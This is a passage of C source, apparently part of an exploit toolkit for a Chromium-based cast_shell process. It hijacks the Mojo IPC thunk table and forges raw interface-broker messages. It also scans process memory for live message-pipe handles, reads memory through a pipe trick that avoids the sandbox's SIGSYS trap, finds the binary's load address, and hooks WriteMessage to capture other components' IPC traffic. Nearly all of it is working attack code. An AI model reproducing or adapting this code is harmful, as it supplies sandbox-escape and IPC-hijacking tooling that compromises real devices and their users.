        }
        json_append_str(outJson, outCap, &pos, "]}");
    }
    json_append_str(outJson, outCap, &pos, "]}");
    return pos;
}

// Mojo client helpers using g_thunks table directly from C.

typedef int (*FnCreateMP)(const void*, u32*, u32*);
typedef int (*FnWriteM)(u32, u32, const void*);
typedef int (*FnReadM)(u32, const void*, u32*);
typedef int (*FnCreateM)(const void*, u32*);
typedef int (*FnDestroyM)(u32);
typedef int (*FnAppendM)(u32, u32, const u32*, u32, const void*, void**, u32*);
typedef int (*FnGetMD)(u32, const void*, void**, u32*, u32*, u32*);
typedef int (*FnCloseH)(u32);

struct MojoThunksHead {
    u32 size;
    void *Initialize;
    void *GetTimeTicksNow;
    FnCloseH Close;
    void *QueryHandleSignalsState;
    FnCreateMP CreateMessagePipe;
    FnWriteM WriteMessage;
    FnReadM ReadMessage;
    void *FuseMessagePipes;
    FnCreateM CreateMessage;
    FnDestroyM DestroyMessage;
    void *SerializeMessage;
    FnAppendM AppendMessageData;
    FnGetMD GetMessageData;
};

static struct MojoThunksHead *g_mt = 0;
static FnCloseH g_fnClose = 0;
static FnCreateMP g_fnCreateMP = 0;
static FnWriteM g_fnWriteM = 0;
static FnReadM g_fnReadM = 0;
static FnCreateM g_fnCreateM = 0;
static FnDestroyM g_fnDestroyM = 0;
static FnAppendM g_fnAppendM = 0;
static FnGetMD g_fnGetMD = 0;
static void (*g_fnQHS_typed)(void) = 0;

void cm_set_thunks(u32 gThunksAddr) {
    g_mt = (struct MojoThunksHead *)gThunksAddr;
    // Load function pointers directly via words (proven to work via callArm; direct C calls via fn ptrs)
    u32 *w = (u32 *)gThunksAddr;
    g_fnClose = (FnCloseH)w[3];
    g_fnCreateMP = (FnCreateMP)w[5];
    g_fnWriteM = (FnWriteM)w[6];
    g_fnReadM = (FnReadM)w[7];
    g_fnCreateM = (FnCreateM)w[9];
    g_fnDestroyM = (FnDestroyM)w[10];
    g_fnAppendM = (FnAppendM)w[12];
    g_fnGetMD = (FnGetMD)w[13];
}

static void sleep_ms_sys(int ms) {
    u32 ts[2];
    while (ms > 0) {
        int chunk = ms > 20 ? 20 : ms;
        ts[0] = 0;
        ts[1] = (u32)chunk * 1000000u;
        sys7(162, (int)ts, 0, 0, 0, 0, 0); // nanosleep
        ms -= chunk;
    }
}

static u32 halign8(u32 x) { return (x + 7u) & ~7u; }

// Write C string bytes (no NUL terminator written into String_Data storage)
static void put_str_bytes(u8 *dst, const char *src, u32 n) {
    for (u32 i = 0; i < n; i++) dst[i] = (u8)src[i];
}

// Build & send GetInterface message with exact wire format.
// mode=0: blink.mojom.BrowserInterfaceBroker.GetInterface(GenericPendingReceiver receiver) (flags=0, v0 header)
// mode=1: service_manager.mojom.InterfaceProvider.GetInterface(string interface_name, handle<message_pipe> pipe) (flags=0, v0 header)
int cm_send_get_interface(u32 brokerH, int mode, const char *ifaceName, u32 *outLocalH, u32 *outErrRet) {
    u32 hA = 0, hB = 0;
    int r = g_fnCreateMP(0, &hA, &hB);
    if (r != 0 || !hA || !hB) { *outErrRet = (u32)r; return 0; }

    u32 mh = 0;
    r = g_fnCreateM(0, &mh);
    if (r != 0 || !mh) {
        g_fnClose(hA); g_fnClose(hB);
        *outErrRet = (u32)r; return 0;
    }

    u32 nameLen = 0;
    while (ifaceName[nameLen] && nameLen < 240) nameLen++;

    // Layout relative to buf:
    // Outer header: [0..24)
    // P (params struct) at 24:
    //   mode 0: P size 16 -> G (GenericPendingReceiver) at 40 (size 24) -> String_Data at 64, chars at 72
    //   mode 1: P size 24 -> String_Data at 48, chars at 56
    u32 charOff = (mode == 0) ? 72u : 56u;
    u32 strDataOff = (mode == 0) ? 64u : 48u;
    u32 totalSize = halign8(charOff + nameLen);

    u32 opt[2]; opt[0] = 8; opt[1] = 1; // struct_size=8, flags=COMMIT_SIZE(1)
    void *buf = 0; u32 bufSize = 0;
    u32 handles[1]; handles[0] = hB;
    r = g_fnAppendM(mh, totalSize, handles, 1, opt, &buf, &bufSize);
    if (r != 0 || !buf) {
        g_fnDestroyM(mh);
        g_fnClose(hA); g_fnClose(hB);
        *outErrRet = (u32)r;
        return 0;
    }

    u32 totalWords = halign8(totalSize) / 4;
    for (u32 i = 0; i < totalWords; i++) ((u32 *)buf)[i] = 0;

    u32 *w = (u32 *)buf;
    // MessageHeader v0 (24 bytes): num_bytes = 24, version = 0
    w[0] = 24;
    w[1] = 0;
    w[2] = 0; // interface_id = 0 (primary)
    w[3] = 0; // method ordinal = 0 (GetInterface)
    w[4] = 0; // flags = 0 (one-way)
    w[5] = 0; // trace_id = 0

    if (mode == 0) {
        // P at buf+24 (w[6]): num_bytes=16, version=0; Pointer at buf+32 (w[8]) -> offset to G(buf+40) from buf+32 = 8
        w[6] = 16; w[7] = 0;
        w[8] = 8;  w[9] = 0;
        // G at buf+40 (w[10]): num_bytes=24, version=0; interface_name Pointer at w[12] (buf+48) -> string at buf+64 => offset 16
        w[10] = 24; w[11] = 0;
        w[12] = 16; w[13] = 0;
        // receiving_pipe Handle_Data at w[14] (buf+56) = 0 (handle index 0); pad w[15] = 0
        w[14] = 0; w[15] = 0;
    } else {
        // P at buf+24 (w[6]): num_bytes=24, version=0; interface_name Pointer at w[8] (buf+32) -> string at buf+48 => offset 16
        w[6] = 24; w[7] = 0;
        w[8] = 16; w[9] = 0;
        // pipe Handle_Data at w[10] (buf+40) = 0; pad w[11] = 0
        w[10] = 0; w[11] = 0;
    }
    // String_Data at strDataOff
    u32 *sw = (u32 *)((u8 *)buf + strDataOff);
    sw[0] = 8u + nameLen; // ArrayHeader.num_bytes = sizeof(ArrayHeader) + len (per BufferWriter)
    sw[1] = nameLen;      // ArrayHeader.num_elements
    put_str_bytes((u8 *)buf + charOff, ifaceName, nameLen);

    r = g_fnWriteM(brokerH, mh, 0);
    if (r != 0) {
        g_fnClose(hA);
        *outErrRet = (u32)r;
        return 0;
    }
    *outLocalH = hA;
    *outErrRet = 0;
    return 1;
}

// Poll local handle hA for waitMs.
// outStats[0]=hA [1]=closed [2]=firstCloseMs [3]=everReadable [4]=finalSat [5]=finalSatPoss [6]=msgLen [7]=firstWord
int cm_poll_local(u32 hA, int waitMs, u32 *outStats, u32 *outMsgBuf) {
    u32 st[2] __attribute__((aligned(8)));
    typedef int (*QFn)(u32, void *);
    QFn qf = (QFn)((u32 *)g_mt)[4];
    int closed = 0, firstCloseMs = -1, everReadable = 0, firstMsgLen = 0;
    u32 firstWord = 0;
    int elapsed = 0;
    for (int i = 0; i < 400 && elapsed < waitMs; i++) {
        int r = qf(hA, st);
        if (r != 0) { closed = 1; if (firstCloseMs < 0) firstCloseMs = elapsed; break; }
        u32 sat = st[0];
        if (sat & 1) {
            everReadable = 1;
            if (!firstMsgLen) {
                u32 mh = 0;
                int rr = g_fnReadM(hA, 0, &mh);
                if (rr == 0 && mh) {
                    void *buf = 0; u32 nb = 0, nh = 0;
                    int gr = g_fnGetMD(mh, 0, &buf, &nb, 0, &nh);
                    if (gr == 0 && buf && nb > 0) {
                        firstMsgLen = (int)nb;
                        int copyB = nb > 96 ? 96 : (int)nb;
                        memcpy(outMsgBuf, buf, copyB);
                        firstWord = *(u32 *)buf;
                    }
                    g_fnDestroyM(mh);
                }
            }
        }
        if ((sat & 4) && !everReadable) {
            closed = 1;
            if (firstCloseMs < 0) firstCloseMs = elapsed;
            break;
        }
        sleep_ms_sys(2);
        elapsed += 2;
    }
    int rf = qf(hA, st);
    outStats[0] = hA;
    outStats[1] = closed;
    outStats[2] = (u32)firstCloseMs;
    outStats[3] = everReadable;
    outStats[4] = (rf == 0) ? st[0] : 0xffffffffu;
    outStats[5] = (rf == 0) ? st[1] : 0xffffffffu;
    outStats[6] = (u32)firstMsgLen;
    outStats[7] = firstWord;
    return 0;
}

int cm_probe_interface(u32 brokerH, u32 mode, const char *ifaceName, int waitMs, u32 *outRec, u32 *outMsgBuf, int keepOpen) {
    u32 hLocal = 0, errRet = 0;
    for (int i = 0; i < 16; i++) outRec[i] = 0;
    outRec[0] = brokerH; outRec[1] = mode;
    int ok = cm_send_get_interface(brokerH, (int)mode, ifaceName, &hLocal, &errRet);
    outRec[2] = (u32)ok;
    outRec[3] = errRet;
    if (!ok) return 0;
    cm_poll_local(hLocal, waitMs, outRec + 4, outMsgBuf);
    if (!keepOpen) {
        g_fnClose(hLocal);
    } else {
        outRec[12] = hLocal;
    }
    return 1;
}

void cm_close_handle(u32 h) { g_fnClose(h); }

// Find handles at a fixed byte offset from pointers to interface-name strings.
// args: [0]=fnQHS, [1]=arr of runtime string VAs (unsorted ok, small), [2]=nArr, [3]=wantOff (signed),
//       [4]=cmemLo, [5]=cmemHi, [6]=outHandles (u32 array), [7]=maxOut
// returns count of unique handles found; writes total loc matches into args[8].
int cm_find_handles_at_offset(u32 *args) {
    u32 fnQHS = args[0];
    u32 *sArr = (u32 *)args[1];
    u32 nArr = args[2];
    int wantOff = (int)args[3];
    u32 cmemLo = args[4], cmemHi = args[5];
    u32 *outH = (u32 *)args[6];
    int maxOut = (int)args[7];

    extern int c_collect_mp_handles(u32, u32);
    int nh = c_collect_mp_handles(fnQHS, 0x37);

    u32 minS = 0xffffffffu, maxS = 0;
    for (u32 i = 0; i < nArr; i++) {
        if (sArr[i] < minS) minS = sArr[i];
        if (sArr[i] > maxS) maxS = sArr[i];
    }

    u32 win[64] __attribute__((aligned(8))); // read loc-128 .. loc+128 (256B = 64 u32)
    int nOut = 0, locMatches = 0;

    for (int r = 0; r < n_runs; r++) {
        u32 s = runs_buf[r][0], e = runs_buf[r][1];
        for (u32 page = s; page < e; page += 4096) {
            int n = c_safe_read(page, (u32)page_buf, 4096);
            if (n < 4096) continue;
            for (int w = 0; w < 1024; w++) {
                u32 p = page_buf[w];
                if (p < minS || p > maxS) continue;
                int hit = 0;
                for (u32 a = 0; a < nArr; a++) if (sArr[a] == p) { hit = 1; break; }
                if (!hit) continue;
                u32 loc = page + (u32)(w * 4);
                if (loc >= cmemLo && loc < cmemHi) continue;
                locMatches++;
                if (c_safe_read(loc - 128, (u32)win, 256) != 256) continue;
                // loc is at win index 32 (128 bytes / 4). handle at loc + wantOff -> index 32 + wantOff/4
                int idx = 32 + (wantOff / 4);
                if (idx < 0 || idx >= 64) continue;
                u32 hv = win[idx];
                if (bsearch_u32(mp_handles_arr, nh, hv) < 0) continue;
                int dup = 0;
                for (int i = 0; i < nOut; i++) if (outH[i] == hv) { dup = 1; break; }
                if (!dup && nOut < maxOut) outH[nOut++] = hv;
            }
        }
    }
    args[8] = (u32)locMatches;
    return nOut;
}


u32 cm_read_thunk_word(u32 a, u32 i) { return ((volatile u32*)a)[i]; }
int cm_gi_close(u32 h) { if (h) g_fnClose(h); return 1; }

int cm_qhs_packed2(u32 h, u32 qfnAddr) {
    typedef int (*QFn)(u32, void *);
    QFn qf = (QFn)qfnAddr;
    u32 st[2] __attribute__((aligned(8)));
    st[0] = st[1] = 0;
    int r = qf(h, st);
    if (r != 0) return -(1000 + r);
    return (int)(0x40000000u | (st[0] & 0xffffu) | ((st[1] & 0xffu) << 16));
}

int cm_gi_send_only(u32 brokerH, u32 mode, u32 namePtr, u32 *outInfo) {
    u32 hLocal = 0, errRet = 0;
    int ok = cm_send_get_interface(brokerH, (int)mode, (const char *)namePtr, &hLocal, &errRet);
    outInfo[0] = (u32)ok; outInfo[1] = errRet; outInfo[2] = hLocal;
    return ok;
}

// Send prebuilt message blob with numHandles fresh message-pipe handles attached (no sys7, pure Mojo).
// args: [0]=hDest, [1]=msgBytesAddr, [2]=msgByteLen, [3]=numHandles, [4]=outLocalHandlesAddr, [5]=outInfoAddr
int cm_send_raw_newpipes(u32 *a) {
    u32 hDest = a[0];
    const u8 *src = (const u8 *)a[1];
    u32 msgLen = a[2];
    u32 nH = a[3];
    u32 *outLocal = (u32 *)a[4];
    u32 *outInfo = (u32 *)a[5];
    outInfo[0] = 0; outInfo[1] = 0;
    if (nH > 16) { outInfo[1] = 999; return 0; }
    u32 hA[16], hB[16], handles[16];
    for (u32 i = 0; i < nH; i++) {
        hA[i] = hB[i] = 0;
        int r = g_fnCreateMP(0, &hA[i], &hB[i]);
        if (r != 0 || !hA[i] || !hB[i]) {
            for (u32 j = 0; j < i; j++) { g_fnClose(hA[j]); g_fnClose(hB[j]); }
            outInfo[1] = (u32)r;
            return 0;
        }
        handles[i] = hB[i];
    }
    u32 mh = 0;
    int r = g_fnCreateM(0, &mh);
    if (r != 0 || !mh) {
        for (u32 i = 0; i < nH; i++) { g_fnClose(hA[i]); g_fnClose(hB[i]); }
        outInfo[1] = (u32)r;
        return 0;
    }
    u32 opt[2]; opt[0] = 8; opt[1] = 1;
    void *buf = 0; u32 bufSize = 0;
    r = g_fnAppendM(mh, msgLen, handles, nH, opt, &buf, &bufSize);
    if (r != 0 || !buf) {
        g_fnDestroyM(mh);
        for (u32 i = 0; i < nH; i++) { g_fnClose(hA[i]); g_fnClose(hB[i]); }
        outInfo[1] = (u32)(r ? r : 999);
        return 0;
    }
    u8 *d8 = (u8 *)buf;
    for (u32 i = 0; i < bufSize; i++) d8[i] = 0;
    memcpy(buf, src, msgLen);
    r = g_fnWriteM(hDest, mh, 0);
    if (r != 0) {
        for (u32 i = 0; i < nH; i++) { g_fnClose(hA[i]); outLocal[i] = 0; }
        outInfo[1] = (u32)r;
        return 0;
    }
    for (u32 i = 0; i < nH; i++) outLocal[i] = hA[i];
    outInfo[0] = 1;
    return 1;
}

// Non-blocking read without sys7/nanosleep: QHS + ReadMessage + GetMessageData + DestroyMessage.
// outInfo: [0]=msgBytesCopied? (we store msg nb), [1]=ReadMessage ret, [2]=st[0] signals, [3]=nh, [4]=rGetMD
int cm_try_read_msg(u32 hPipe, u32 outBuf, u32 maxBytes, u32 *outInfo) {
    typedef int (*QFn)(u32, void *);
    QFn qf = (QFn)((u32 *)g_mt)[4];
    u32 st[2] __attribute__((aligned(8)));
    st[0] = st[1] = 0;
    outInfo[0] = 0; outInfo[1] = 0; outInfo[2] = 0; outInfo[3] = 0; outInfo[4] = 0;
    int qr = qf(hPipe, st);
    outInfo[2] = st[0];
    if (qr != 0) { outInfo[1] = (u32)(-1000 - qr); return -1; }
    if (!(st[0] & 1)) return 0; // not readable now
    u32 mh = 0;
    int rr = g_fnReadM(hPipe, 0, &mh);
    outInfo[1] = (u32)rr;
    if (rr != 0 || !mh) return -2;
    void *buf = 0; u32 nb = 0, nh = 0;
    int gr = g_fnGetMD(mh, 0, &buf, &nb, 0, &nh);
    outInfo[3] = nh;
    outInfo[0] = nb;
    outInfo[4] = (u32)gr;
    if (gr == 0 && buf && nb > 0) {
        u32 n = nb > maxBytes ? maxBytes : nb;
        u8 *d = (u8 *)outBuf;
        u8 *s = (u8 *)buf;
        for (u32 i = 0; i < n; i++) d[i] = s[i];
    }
    g_fnDestroyM(mh);
    return (gr == 0) ? 1 : -3;
}

// Safe page read through pipe - never SIGSEGVs on PROT_NONE, always leaves pipe empty & synchronized.
static u32 fs_page[1024] __attribute__((aligned(8)));
static u32 fs_tmp[1024] __attribute__((aligned(8)));

static int fs_read_page(u32 page, u32 *dst) {
    int wr = sys7(4, g_pipe_wr, (int)page, 4096, 0, 0, 0); // write() allowed (no SIGSYS trap)
    if (wr == 4096) {
        int got = 0;
        while (got < 4096) {
            int rd = sys7(3, g_pipe_rd, (int)((u8 *)dst + got), 4096 - got, 0, 0, 0);
            if (rd <= 0) break;
            got += rd;
        }
        return got == 4096 ? 1 : 0;
    } else if (wr > 0) {
        int got = 0;
        while (got < wr) {
            int rd = sys7(3, g_pipe_rd, (int)((u8 *)fs_tmp + got), wr - got, 0, 0, 0);
            if (rd <= 0) break;
            got += rd;
        }
        return 0;
    }
    return 0;
}

// Find cast_shell ELF base via safe pipe reads (phdr contains p_vaddr == 0x3913000)
u32 cm_find_ebcs(u32 lo, u32 hi) {
    u32 *ph = fs_tmp;
    for (u32 e = lo; e < hi; e += 4096) {
        if (!fs_read_page(e, fs_page)) continue;
        if (fs_page[0] != 0x464c457f) continue;
        u32 phoff = fs_page[7];
        u32 phnum = fs_page[11] & 0xffff;
        if (phnum < 1 || phnum > 30 || phoff > 1024) continue;
        int len = (int)(phnum * 32);
        int wr = sys7(4, g_pipe_wr, (int)(e + phoff), len, 0, 0, 0);
        if (wr != len) {
            if (wr > 0) { int got=0; while (got<wr) { int rd=sys7(3, g_pipe_rd, (int)((u8*)fs_tmp+got), wr-got, 0,0,0); if (rd<=0) break; got+=rd; } }
            continue;
        }
        int got = 0;
        while (got < len) {
            int rd = sys7(3, g_pipe_rd, (int)((u8*)fs_tmp + got), len - got, 0,0,0);
            if (rd <= 0) break;
            got += rd;
        }
        if (got != len) continue;
        for (u32 j = 0; j < phnum; j++) {
            if (ph[j*8 + 2] == 0x3913000) return e;
        }
    }
    return 0;
}

// Scan [lo,hi) for live Connector vtable objects with tags in wantTags[] and LIVE message_pipe_ handles
// (QHS check identical to proven cm_map_all_connectors: qr==0 && st[1]==0x37; also record st[0] into outSat).
// args: [0]=scanLo, [1]=scanHi, [2]=connVptr, [3]=fnQHS, [4]=nTags, [5]=wantTagsRtPtr, [6]=countsPtr, [7]=outBufBase (64 handles + 64 sats per tag)
int cm_fs_scan_live(u32 *args) {
    u32 lo = args[0], hi = args[1], vt = args[2], fnQHS = args[3];
    u32 nTags = args[4];
    u32 *wantTags = (u32 *)args[5], *counts = (u32 *)args[6];
    u32 outBase = args[7];
    typedef int (*QFn)(u32, void *);
    QFn qf = (QFn)fnQHS;
    u32 st[2] __attribute__((aligned(8)));
    for (u32 i = 0; i < nTags; i++) counts[i] = 0;
    for (u32 page = lo; page < hi; page += 4096) {
        u32 mc = 0;
        int mr = sys7(219, (int)page, 4096, (int)&mc, 0, 0, 0); // mincore
        if (mr != 0) continue;
        if (!fs_read_page(page, fs_page)) continue;
        for (int w = 0; w < 1024; w++) {
            if (fs_page[w] != vt) continue;
            u32 cb = page + (u32)(w * 4);
            u32 off8 = cb & 4095u;
            if (off8 + 220 > 4096) continue;
            u32 *p8 = (u32 *)((u8 *)fs_page + off8);
            u32 h = p8[2];
            u32 tag = p8[54];
            if (h < 1 || h > 8192) continue;
            for (u32 ti = 0; ti < nTags; ti++) {
                if (wantTags[ti] != tag) continue;
                u32 cnt = counts[ti];
                if (cnt >= 64) continue;
                u32 *dstH = (u32 *)(outBase + ti * 512);
                u32 *dstS = (u32 *)(outBase + ti * 512 + 256);
                int dup = 0;
                for (u32 k = 0; k < cnt; k++) if (dstH[k] == h) { dup = 1; break; }
                if (dup) continue;
                st[0] = st[1] = 0;
                int qr = qf(h, st);
                if (qr != 0 || st[1] != 0x37) continue; // strict filter from cm_map_all_connectors
                dstH[cnt] = h;
                dstS[cnt] = st[0];
                counts[ti] = cnt + 1;
            }
        }
    }
    return 0;
}

// Read message including attached handles (outInfo[16..16+nh-1]) into outBuf. Never destroys handles without reading them.
int cm_read_msg_ext(u32 hPipe, u32 outBuf, u32 maxBytes, u32 *outInfo) {
    typedef int (*QFn)(u32, void *);
    QFn qf = (QFn)((u32 *)g_mt)[4];
    u32 st[2] __attribute__((aligned(8)));
    st[0] = st[1] = 0;
    for (int i = 0; i < 48; i++) outInfo[i] = 0;
    int qr = qf(hPipe, st);
    outInfo[2] = st[0];
    if (qr != 0) { outInfo[1] = (u32)(-1000 - qr); return -1; }
    if (!(st[0] & 1)) return 0;
    u32 mh = 0;
    int rr = g_fnReadM(hPipe, 0, &mh);
    outInfo[1] = (u32)rr;
    if (rr != 0 || !mh) return -2;
    void *buf = 0; u32 nb = 0, nh = 0;
    int gr = g_fnGetMD(mh, 0, &buf, &nb, 0, &nh);
    outInfo[4] = (u32)gr;
    u32 hArr[64];
    for (int i = 0; i < 64; i++) hArr[i] = 0;
    void *buf2 = 0; u32 nb2 = 0, nh2 = nh;
    int gr2 = -1;
    if (nh > 0) {
        if (nh > 64) nh2 = 64;
        gr2 = g_fnGetMD(mh, 0, &buf2, &nb2, hArr, &nh2);
        for (u32 i = 0; i < 48 && i < nh2; i++) outInfo[16 + i] = hArr[i];
        outInfo[6] = nh2;
        outInfo[5] = (u32)gr2;
    }
    u32 finalNb = (gr2 == 0) ? nb2 : nb;
    u8 *src = (u8 *)((gr2 == 0 && buf2) ? buf2 : buf);
    outInfo[0] = finalNb;
    outInfo[3] = nh;
    if (src && finalNb > 0) {
        u32 n = finalNb > maxBytes ? maxBytes : finalNb;
        u8 *d = (u8 *)outBuf;
        for (u32 i = 0; i < n; i++) d[i] = src[i];
    }
    g_fnDestroyM(mh);
    return 1;
}

// Read data from DataPipeConsumer handle using MojoSystemThunks ReadData (w[21]).
int cm_dp_read(u32 hDp, u32 outBuf, u32 maxBytes, u32 *outInfo) {
    typedef int (*QFn)(u32, void *);
    QFn qf = (QFn)((u32 *)g_mt)[4];
    typedef int (*RdFn)(u32, void *, void *, u32 *);
    RdFn rd = (RdFn)((u32 *)g_mt)[21];
    u32 st[2] __attribute__((aligned(8)));
    st[0] = st[1] = 0;
    qf(hDp, st);
    u32 ropt[2]; ropt[0] = 8; ropt[1] = 0;
    u32 n = maxBytes;
    int r = rd(hDp, ropt, (void *)outBuf, &n);
    outInfo[0] = (u32)r;
    outInfo[1] = n;
    outInfo[2] = st[0];
    return r;
}

// Enumerate ALL live Connector objects (vtable match, message_pipe handle valid, QHS possible==0x37).
// Writes per record in outBuf: [h, st0, tag_ptr, str_len, tag_bytes_padded_to_64] (80 bytes per record).
// args: [0]=scanLo, [1]=scanHi, [2]=connVptr, [3]=fnQHS, [4]=outBase, [5]=maxRecs, [6]=outCountAddr, [7]=outTagStringsOk
int cm_enum_all_connectors(u32 *args) {
    u32 lo = args[0], hi = args[1], vt = args[2], fnQHS = args[3];
    u32 outBase = args[4], maxRecs = args[5], outCntAddr = args[6];
    typedef int (*QFn)(u32, void *);
    QFn qf = (QFn)fnQHS;
    u32 st[2] __attribute__((aligned(8)));
    int nRec = 0;
    for (u32 page = lo; page < hi && nRec < (int)maxRecs; page += 4096) {
        u32 mc = 0;
        int mr = sys7(219, (int)page, 4096, (int)&mc, 0, 0, 0); // mincore
        if (mr != 0) continue;
        if (!fs_read_page(page, fs_page)) continue;
        for (int w = 0; w < 1024 && nRec < (int)maxRecs; w++) {
            if (fs_page[w] != vt) continue;
            u32 cb = page + (u32)(w * 4);
            u32 off8 = cb & 4095u;
            if (off8 + 220 > 4096) continue;
            u32 *p8 = (u32 *)((u8 *)fs_page + off8);
            u32 h = p8[2];
            u32 tag = p8[54];
            if (h < 1 || h > 8192) continue;
            // dedup against already collected
            int dup = 0;
            for (int r = 0; r < nRec; r++) {
                u32 prevH = ((u32 *)(outBase + r * 80))[0];
                if (prevH == h) { dup = 1; break; }
            }
            if (dup) continue;
            st[0] = st[1] = 0;
            int qr = qf(h, st);
            if (qr != 0 || st[1] != 0x37) continue;
            u32 *rec = (u32 *)(outBase + nRec * 80);
            rec[0] = h;
            rec[1] = st[0];
            rec[2] = tag;
            rec[3] = 0;
            // safely read tag string via c_safe_read into rec+4 (up to 72 bytes)
            if (tag >= 0x10000) {
                u32 tmpb[20];
                int got = c_safe_read(tag, (u32)tmpb, 72);
                u32 slen = 0;
                if (got > 0) {
                    // copy into rec[4..] (16 words = 64 bytes max)
                    u32 maxc = got > 64 ? 64 : (u32)got;
                    for (u32 i = 0; i < maxc; i += 4) {
                        u32 chunk = 0;
                        for (int k = 0; k < 4; k++) {
                            if (i + k < (u32)got) {
                                u32 byteval = ((tmpb[(i+k)/4] >> (((i+k)%4)*8)) & 0xff);
                                chunk |= (byteval << (k*8));
                            }
                        }
                        rec[4 + (i/4)] = chunk;
                    }
                    // compute strlen until 0
                    for (u32 j = 0; j < 64; j++) {
                        u32 bval = ((rec[4 + j/4] >> ((j%4)*8)) & 0xff);
                        if (bval == 0) break;
                        slen = j + 1;
                    }
                }
                rec[3] = slen;
            }
            nRec++;
        }
    }
    *(u32 *)outCntAddr = (u32)nRec;
    return nRec;
}

// Create a pair of Mojo message pipe handles; writes h0 to out2[0], h1 to out2[1]. Returns MojoResult.
int cm_create_mp(u32 out2Addr) {
    u32 *out2 = (u32 *)out2Addr;
    out2[0] = out2[1] = 0;
    int r = g_fnCreateMP(0, &out2[0], &out2[1]);
    if (r != 0 || !out2[0] || !out2[1]) {
        if (out2[0]) g_fnClose(out2[0]);
        if (out2[1]) g_fnClose(out2[1]);
        out2[0] = out2[1] = 0;
        return r ? r : -999;
    }
    return 0;
}

// Send prebuilt raw message bytes with caller-specified handles array.
// args: [0]=hDest, [1]=msgAddr, [2]=msgLen, [3]=handlesAddr, [4]=nH (0..16)
// info written to handlesAddr+nH*4? No: write info at outInfo fixed: use outInfo = handlesAddr + 64 (caller allocs 64 words+8).
int cm_send_with_handles(u32 *args) {
    u32 hDest = args[0];
    const u8 *src = (const u8 *)args[1];
    u32 msgLen = args[2];
    u32 *handles = (u32 *)args[3];
    u32 nH = args[4];
    u32 *outInfo = (u32 *)(handles + 64);
    outInfo[0] = 0; outInfo[1] = 0;
    if (nH > 16) { outInfo[1] = 999; return 0; }
    u32 mh = 0;
    int r = g_fnCreateM(0, &mh);
    if (r != 0 || !mh) { outInfo[1] = (u32)r; return 0; }
    u32 opt[2]; opt[0] = 8; opt[1] = 1;
    void *buf = 0; u32 bufSize = 0;
    r = g_fnAppendM(mh, msgLen, (nH ? handles : 0), nH, opt, &buf, &bufSize);
    if (r != 0 || !buf) {
        g_fnDestroyM(mh);
        outInfo[1] = (u32)(r ? r : 999);
        return 0;
    }
    u8 *d8 = (u8 *)buf;
    for (u32 i = 0; i < bufSize; i++) d8[i] = 0;
    memcpy(buf, src, msgLen);
    r = g_fnWriteM(hDest, mh, 0);
    if (r != 0) { outInfo[1] = (u32)r; return 0; }
    outInfo[0] = 1;
    return 1;
}

static u32 g_wmOrig = 0;
static u32 g_capOut = 0;
static volatile u32 *g_capInfo = 0;
static u32 g_capEn = 0;
static int __attribute__((aligned(4))) wm_hook(u32 hPipe, u32 mh, const void *flags) {
    if (g_capEn && g_capInfo && g_capOut && g_capInfo[0] == 0) {
        void *buf = 0; u32 nb = 0, nh = 0;
        int gr = g_fnGetMD(mh, 0, &buf, &nb, 0, &nh);
        if (gr == 0 && buf && nb >= 64 && nb <= 65536 && nh == 2) {
            u32 h0=0, h1=0, h2=0, h6=0, rel=0, rnb=0;
            memcpy(&h0, (const u8*)buf + 0, 4);
            memcpy(&h1, (const u8*)buf + 4, 4);
            memcpy(&h2, (const u8*)buf + 12, 4);
            memcpy(&h6, (const u8*)buf + 24, 4);
            memcpy(&rel, (const u8*)buf + 48, 4);
            if (h0 == 24 && h1 == 0 && h2 == 0 && h6 == 48 && rel > 0) {
                u32 rr_off = 48 + rel;
                if (rr_off + 192 <= nb) {
                    memcpy(&rnb, (const u8*)buf + rr_off, 4);
                    if (rnb == 192) {
                        memcpy((void *)g_capOut, buf, nb);
                        g_capInfo[1] = nb;
                        g_capInfo[2] = nh;
                        g_capInfo[0] = 1;
                    }
                }
            }
        }
    }
    return ((FnWriteM)g_wmOrig)(hPipe, mh, flags);
}
int cm_wm_hook_install(u32 outAddr, u32 infoAddr) {
    if (!g_mt || !g_fnWriteM || !g_fnGetMD) return -1;
    if (g_capEn) return -2;
    g_wmOrig = (u32)g_fnWriteM;
    g_capOut = outAddr;
    g_capInfo = (volatile u32 *)infoAddr;
    g_capInfo[0] = 0; g_capInfo[1] = 0; g_capInfo[2] = 0;
    g_capEn = 1;
    ((u32 *)g_mt)[6] = (u32)wm_hook;
    return 1;
}
int cm_wm_hook_remove(void) {
    if (!g_mt || !g_wmOrig) return -1;
    if (!g_capEn) return 0;
    g_capEn = 0;
    ((u32 *)g_mt)[6] = g_wmOrig;
    return 1;
}
